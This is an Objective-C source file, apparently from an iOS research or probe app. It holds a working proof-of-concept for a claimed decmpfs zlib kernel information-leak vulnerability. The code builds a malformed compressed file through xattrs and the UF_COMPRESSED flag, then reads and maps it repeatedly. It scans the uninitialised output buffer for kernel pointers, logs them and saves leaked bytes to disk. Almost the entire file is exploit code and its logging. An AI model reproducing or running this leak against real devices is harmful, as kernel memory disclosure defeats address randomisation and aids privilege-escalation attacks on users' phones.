// ProbeDecmpfs.m
//
// CVE-2026-132412 — AppleFSCompressionTypeZlib is missing the per-chunk output
// size validation (fixed in iOS 27.2; this device is 27.0.1).
//
// The file is a decmpfs "type 10" (Stored) file backed by a ResourceFork with
// two chunks: chunk0 decompresses to 16 bytes (short), chunk1 to a full 64 KiB.
// did_read (65552) covers both assumed windows, so the zero fill only touches
// chunk1 and the unwritten tail of chunk0's 64 KiB output window — bytes the
// 128 KiB output buffer held before — is returned to userspace.
//
// Everything stays inside this app's own container; only open/fsetxattr/
// fchflags/mmap/madvise/msync/read are used.

#import <Foundation/Foundation.h>
#import <fcntl.h>
#import <unistd.h>
#import <errno.h>
#import <string.h>
#import <stdint.h>
#import <sys/mman.h>
#import <sys/stat.h>
#import <sys/xattr.h>
#import "ProbeLog.h"
#import "Probes.h"

#define DEC_CHUNK 65536u
#define DEC_SIZE  (2u * DEC_CHUNK)
#define DEC_LOOPS 64

static uint8_t g_rsrc[12 + 17 + 1 + DEC_CHUNK];
static uint8_t g_readbuf[DEC_SIZE];

static NSString *DecDocs(void) {
    NSArray *d = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    return d.firstObject ?: NSTemporaryDirectory();
}

static int DecIsKernelPtr(uint64_t q) {
    return (q >> 48) == 0xffff;
}

void ProbeDecmpfs(void) {
    NSString *docs = DecDocs();
    NSString *path = [docs stringByAppendingPathComponent:@"decmpfs_leak.bin"];
    const char *p = path.fileSystemRepresentation;

    [[ProbeLog shared] log:@"decmpfs: start path=%@", path];

    // ---- build the malformed compressed file --------------------------------
    // header: magic "cmpf" LE, type 10, uncompressed_size 131072
    uint8_t hdr[16] = { 'f','p','m','c', 10,0,0,0, 0x00,0x00,0x02,0x00, 0,0,0,0 };

    uint32_t table[3] = { 12, 12 + 17, (uint32_t)sizeof(g_rsrc) };
    memcpy(g_rsrc, table, sizeof(table));
    g_rsrc[12] = 0xCC; memset(g_rsrc + 13, 0xAA, 16);
    g_rsrc[29] = 0xCC; memset(g_rsrc + 30, 0xBB, DEC_CHUNK);
    [[ProbeLog shared] log:@"decmpfs: rsrc size=%zu table={12,29,%zu}",
        sizeof(g_rsrc), sizeof(g_rsrc)];

    unlink(p);
    int fd = open(p, O_CREAT | O_TRUNC | O_RDWR, 0644);
    if (fd < 0) {
        [[ProbeLog shared] log:@"decmpfs: open fail errno=%d(%s)", errno, strerror(errno)];
        return;
    }

    errno = 0;
    int r1 = fsetxattr(fd, "com.apple.decmpfs", hdr, sizeof(hdr), 0, 0);
    int e1 = errno;
    [[ProbeLog shared] log:@"decmpfs: fsetxattr(decmpfs) -> %d errno=%d(%s)", r1, e1, strerror(e1)];

    errno = 0;
    int r2 = fsetxattr(fd, "com.apple.ResourceFork", g_rsrc, sizeof(g_rsrc), 0, 0);
    int e2 = errno;
    [[ProbeLog shared] log:@"decmpfs: fsetxattr(ResourceFork) -> %d errno=%d(%s)", r2, e2, strerror(e2)];

    errno = 0;
    int r3 = fchflags(fd, 0x20); /* UF_COMPRESSED */
    int e3 = errno;
    [[ProbeLog shared] log:@"decmpfs: fchflags(UF_COMPRESSED) -> %d errno=%d(%s)", r3, e3, strerror(e3)];

    if (r1 != 0 || r2 != 0 || r3 != 0) {
        [[ProbeLog shared] log:@"decmpfs: SETUP FAILED (xattr/flags not permitted) — stop"];
        close(fd);
        return;
    }
    close(fd);

    // ---- read() probe (patched systems return 0 / EINVAL) -------------------
    fd = open(p, O_RDONLY);
    if (fd < 0) { [[ProbeLog shared] log:@"decmpfs: reopen fail errno=%d", errno]; return; }
    errno = 0;
    ssize_t rn = read(fd, g_readbuf, sizeof(g_readbuf));
    int re = errno;
    [[ProbeLog shared] log:@"decmpfs: read(%u) -> %zd errno=%d(%s)%s",
        DEC_SIZE, rn, re, strerror(re), (rn <= 0) ? "  PATCHED-or-rejected" : "  DECODER-ACCEPTED"];
    if (rn <= 0) {
        close(fd);
        [[ProbeLog shared] log:@"decmpfs: done (no leak on this build)"];
        return;
    }

    // ---- mmap + repeated leak ------------------------------------------------
    uint8_t *m = mmap(NULL, DEC_SIZE, PROT_READ, MAP_SHARED, fd, 0);
    if (m == MAP_FAILED) {
        [[ProbeLog shared] log:@"decmpfs: mmap fail errno=%d", errno];
        close(fd);
        return;
    }

    uint64_t best_nz = 0;
    int best_i = -1;
    uint64_t kern_total = 0;
    uint64_t sample_vals[16] = {0};
    int sample_n = 0;

    for (int it = 0; it < DEC_LOOPS; it++) {
        madvise(m, DEC_SIZE, MADV_WILLNEED);
        volatile uint8_t touch = m[DEC_CHUNK];
        (void)touch;

        const uint8_t *leak = m + 16;       // chunk0 wrote 16 bytes only
        size_t n = DEC_CHUNK - 16;
        uint64_t nz = 0, kn = 0;
        uint64_t first_k = 0;
        for (size_t k = 0; k < n; k++) if (leak[k]) nz++;
        for (size_t k = 0; k + 8 <= n; k += 8) {
            uint64_t q; memcpy(&q, leak + k, 8);
            if (DecIsKernelPtr(q)) { kn++; if (!first_k) first_k = q; }
        }
        if (kn && sample_n < 16) sample_vals[sample_n++] = first_k;

        int sanity_aa = (m[0] == 0xAA && m[1] == 0xAA && m[15] == 0xAA);
        int sanity_bb = (m[DEC_CHUNK + 1] == 0xBB);

        if (it < 8 || it % 8 == 0 || nz > best_nz) {
            [[ProbeLog shared] log:@"decmpfs: it=%d nz=%llu/65520 kernptr=%llu firstk=0x%016llx aa=%d bb=%d head=%02x%02x%02x%02x",
                it, (unsigned long long)nz, (unsigned long long)kn,
                (unsigned long long)first_k, sanity_aa, sanity_bb,
                leak[0], leak[1], leak[2], leak[3]];
        }

        if ((int)nz > (int)best_nz) {
            best_nz = nz; best_i = it;
            NSData *d = [NSData dataWithBytes:leak length:n];
            [d writeToFile:[docs stringByAppendingPathComponent:@"leak_sample.bin"] atomically:YES];
        }
        kern_total += kn;

        msync(m, DEC_SIZE, MS_INVALIDATE);   // evict; next loop decodes again
    }

    [[ProbeLog shared] log:@"decmpfs: summary loops=%d best_nz=%llu at it=%d kernptr_total=%llu",
        DEC_LOOPS, (unsigned long long)best_nz, best_i, (unsigned long long)kern_total];
    for (int i = 0; i < sample_n; i++) {
        [[ProbeLog shared] log:@"decmpfs: kernptr[%d]=0x%016llx", i,
            (unsigned long long)sample_vals[i]];
    }

    munmap(m, DEC_SIZE);
    close(fd);
    [[ProbeLog shared] log:@"decmpfs: done"];
}
